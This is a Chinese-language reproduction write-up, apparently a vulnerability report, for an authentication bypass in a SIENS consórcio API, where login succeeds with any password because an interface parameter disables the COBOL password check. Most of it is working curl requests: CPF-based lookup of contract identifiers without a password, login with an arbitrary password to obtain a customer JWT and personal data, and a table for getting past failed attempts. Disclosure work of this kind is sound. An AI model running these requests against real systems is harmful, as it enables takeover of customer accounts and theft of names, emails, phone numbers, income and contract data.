# SIENS API /consorciado/login —— tipo acesso=2 使 COBOL 跳过口令校验

> 复现用样板。客户姓名/CPF/邮箱/电话等真实数据一律脱敏，凭据以 `<AUTORIZADO>` 代替。

## 0. 前置

| 项 | 说明 |
|---|---|
| API | `https://siensapi.<org>:8443/`（本环境解析到 AWS ELB） |
| 平台密钥 | 请求头 `autorizado`，从前端 SPA 主包现场抠（`api-ferraz-...` 形态，构建 hash 会变） |
| 身份材料 | 一个真实 CPF/CNPJ（11/14 位，带前导零） |
| 合同定位 | `grupo`(5 位) / `quota`(4 位) / `digito`(2 位) |
| 固定头 | `segmento: BAS`、`codemp: 01`（本环境；其他租户可能不同） |
| 网络 | 必须 `--noproxy '*'`（或 `trust_env=False`）；走代理会拿到假 200 |

## 1. 仅凭 CPF 取 grupo/quota/digito（无需口令）

```bash
curl -sk --noproxy '*' \
  "https://siensapi.<org>:8443/consorciado/consolidada?cpfCnpj=<CPF>" \
  -H 'autorizado: <AUTORIZADO>' -H 'Codemp: 01' -H 'Codusr: 000001'
```

期望：

```json
HTTP 200
{"naoContempladas":[{"grupo":"02000","cota":"0002","digito":"00", "...":"..."}]}
```

失败：`403` 但正文含 `ERRO[!J][Prog: 1214/1214]...CPF/CNPJ (...) não cadastrado` = 已进后台业务层，只是 CPF 不存在；`404 Autorizado sem validaçāo` = `autorizado` 头缺失/错误。

## 2. 任意口令登录（核心绕过）

```bash
curl -sk --noproxy '*' -X POST \
  "https://siensapi.<org>:8443/consorciado/login" \
  -H 'Content-Type: application/json' \
  -H 'segmento: BAS' \
  -H 'codemp: 01' \
  -H 'autorizado: <AUTORIZADO>' \
  --data '{"grupo":"<GRUPO>","quota":"<QUOTA>","digito":"<DIG>","senha":"000000","cpfCnpj":"<CPF>"}'
```

期望（`senha` 从未设置过也成立）：

```json
HTTP 200
{
  "statusRetorno": "OK",
  "usuarioNome": "<客户姓名>",
  "consorciadoCpfCnpj": "<CPF>",
  "consorciadoEmail": "<邮箱>",
  "consorciadoTelefoneAtendimento": "<电话>",
  "consorciadoValorRenda": "<额度>",
  "consorciados": [ /* 合同/配额列表 */ ],
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
}
```

## 3. 判据与负控

1. **同客户换 senha**：`000000`、`999999`、随机串 → 全部 200 `statusRetorno=OK`，身份字段一致，仅 `token` 不同。
2. **正确口令对照**：用真实口令 → 响应与任意口令无差别（差异只在 token 的 iat）。
3. **错误 CPF**：`cpfCnpj=00000000000` 或另一个不存在号码 →
   ```json
   {"mensagem":"CNPJ/CPF incorreto"}
   ```
   证明：CPF 被校验，口令不被校验。
4. **跨客户/跨合同**：换第二组 `grupo/quota/digito` + 对应 CPF 的第二个客户 → 同样 200 OK。排除个例/缓存。
5. **需客户 token 的端点**（可选，证明拿到的会话是真货）：
   ```bash
   curl -sk --noproxy '*' -i "https://siensapi.<org>:8443/consorciado/extrato" \
     -H 'autorizado: <AUTORIZADO>' -H "Authorization: Bearer <token>"
   ```
   无 token 时 401 `Erro na validaçāo do token`。

## 4. 根因（服务端实证）

API 把每次调用的 COBOL 入参落盘：

```
/siens/v8/siensnet/tmps/net0000.int.<pid>.<seq>.siens-api-v2.param
```

参数串中 `tipo acesso` 位为 **2**（报文第 23 项即回显 `Acesso: CPF/CNPJ`）：

```
...13579111000000000000202000...
                          ^ 该位=2
```

把该位改成 **1** 后用同一运行时重放：

```bash
/opt/bin/cobrun -F net0000.int
```

- `senha=999999` → `ERRO[!E][Prog: 0000/0000][Grupo/Cota (02000/0231.00) com a SENHA incorreta.`
- 正确口令 → `OK[!1]`

结论：Node 封装层固定下发 `tipo acesso=2`，COBOL `net0000` 在该模式的设计语义（「按 CPF/CNPJ 访问」）下跳过 `senha` 比对；这不是口令泄露、不是弱口令，而是认证逻辑被接口层参数直接取消。

## 5. 常见失败原因

| 现象 | 原因 |
|---|---|
| 200 但 body 是代理页 | 未 `--noproxy '*'` / `trust_env` 未关 |
| `404 Autorizado sem validaçāo` | `autorizado` 头缺失或密钥过期（重抠 bundle） |
| `CNPJ/CPF incorreto` | CPF 格式/存在性问题（前导零最常见），别换 senha |
| `Grupo/Cota (...) com a SENHA incorreta.` | 目标已把该位恢复为 1 或在网关补了口令校验 → 本条失效 |
| 查不到合同 | grupo 5 位 / quota 4 位 / digito 2 位未补零 |
| 401 `Erro na validaçāo do token` | 该路由确实需要客户 JWT，说明上一层已过、问题在本层 |

## 6. 影响链

```
CPF（泄露列表或 /consorciado/consolidada 可枚举）
   └─> consolidada 返回 grupo/quota/digito
          └─> /consorciado/login 任意 senha
                 └─> 客户 JWT + 姓名/邮箱/电话/收入/合同列表
                        └─> 需客户身份的业务端点（如 /consorciado/extrato）
```

即：**持有一个 CPF 即可零口令接管该 consórcio 客户的在线会话**。